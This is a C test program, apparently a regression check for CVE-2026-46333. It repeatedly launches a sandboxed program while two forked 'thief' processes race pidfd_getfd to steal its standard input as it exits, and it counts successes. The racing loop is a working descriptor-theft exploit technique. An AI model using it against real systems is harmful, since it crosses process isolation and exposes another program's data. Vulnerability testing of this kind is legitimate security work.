// SPDX-FileCopyrightText: 2025-2026 WitteShadovv
// SPDX-License-Identifier: GPL-3.0-or-later
//
// exit_race UID GID WINDOW_GID STARTS PROGRAM
//
// Whether a program of the operator (UID, GID) can take the standard input of
// PROGRAM, the window's program, as it ends. A process that ends gives up its
// memory before its descriptors, and with the memory the mark that it may not
// be attached to; kernels before the fix of CVE-2026-46333 then let any
// process with the same ids take its descriptors (pidfd_getfd).
//
// PROGRAM is started STARTS times as the launcher starts the window: UID,
// WINDOW_GID and no other group, no_new_privs, a session of its own, a socket
// as its input. It finds no display and ends by itself. Two processes of the
// operator try to take its input without a pause from its start to its end.
// Prints `starts S refused R taken T`: T counts the starts in which one did.

#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <grp.h>
#include <poll.h>
#include <stdatomic.h>
#include <stdio.h>
#include <stdlib.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <unistd.h>

#define THIEVES 2

struct shared {
  atomic_int pid;    // the program that runs now
  atomic_int round;  // counts the starts
  atomic_int over;   // no more starts
  atomic_int done[THIEVES];
  atomic_long refused;
  atomic_int taken;  // the last round in which one took it
};

static int become(uid_t uid, gid_t gid) {
  return setgroups(0, NULL) != 0 || setgid(gid) != 0 || setuid(uid) != 0;
}

static void thief(struct shared *s, int me, uid_t uid, gid_t gid) {
  if (become(uid, gid)) _exit(3);
  for (int seen = 0; !atomic_load(&s->over);) {
    int round = atomic_load(&s->round);
    if (round == seen) continue;
    seen = round;
    int process = (int)syscall(SYS_pidfd_open, atomic_load(&s->pid), 0);
    long refused = 0;
    while (process >= 0) {
      int fd = (int)syscall(SYS_pidfd_getfd, process, 0, 0);
      if (fd >= 0) {
        close(fd);
        atomic_store(&s->taken, round);
        break;
      }
      // Its descriptors are gone, or it is.
      if (errno != EPERM) break;
      // A kernel with the fix refuses for a process that ended too. A pidfd
      // reads as ready once its descriptors are gone.
      struct pollfd ended = {.fd = process, .events = POLLIN};
      if (++refused % 64 == 0 && poll(&ended, 1, 0) > 0) break;
    }
    if (process >= 0) close(process);
    atomic_fetch_add(&s->refused, refused);
    atomic_store(&s->done[me], round);
  }
  _exit(0);
}

int main(int argc, char **argv) {
  if (argc != 6) return 2;
  uid_t uid = (uid_t)atoi(argv[1]);
  gid_t gid = (gid_t)atoi(argv[2]), window_gid = (gid_t)atoi(argv[3]);
  int starts = atoi(argv[4]), taken = 0;
  struct shared *s = mmap(NULL, sizeof *s, PROT_READ | PROT_WRITE,
                          MAP_SHARED | MAP_ANONYMOUS, -1, 0);
  if (s == MAP_FAILED) return 1;
  for (int i = 0; i < THIEVES; i++)
    if (fork() == 0) thief(s, i, uid, gid);
  for (int round = 1; round <= starts; round++) {
    int ends[2];
    if (socketpair(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0, ends) != 0) return 1;
    pid_t pid = fork();
    if (pid == 0) {
      int null = open("/dev/null", O_WRONLY | O_CLOEXEC);
      dup2(ends[1], 0);
      dup2(null, 1);
      dup2(null, 2);
      if (become(uid, window_gid) || setsid() < 0 ||
          prctl(PR_SET_NO_NEW_PRIVS, 1, 0, 0, 0) != 0)
        _exit(3);
      char *args[] = {"session", NULL}, *none[] = {NULL};
      execve(argv[5], args, none);
      _exit(4);
    }
    close(ends[0]);
    close(ends[1]);
    atomic_store(&s->pid, pid);
    atomic_store(&s->round, round);
    int status = 0;
    // Left a zombie until both looked at it, so its pid is not used again.
    siginfo_t info;
    waitid(P_PID, (id_t)pid, &info, WEXITED | WNOWAIT);
    for (int i = 0; i < THIEVES; i++)
      while (atomic_load(&s->done[i]) != round) usleep(50);
    waitpid(pid, &status, 0);
    if (WIFEXITED(status) && (WEXITSTATUS(status) == 3 || WEXITSTATUS(status) == 4)) {
      fprintf(stderr, "the program did not start: %d\n", WEXITSTATUS(status));
      atomic_store(&s->over, 1);
      return 1;
    }
    taken += atomic_load(&s->taken) == round;
  }
  atomic_store(&s->over, 1);
  while (wait(NULL) > 0) {
  }
  printf("starts %d refused %ld taken %d\n", starts, atomic_load(&s->refused), taken);
  return 0;
}
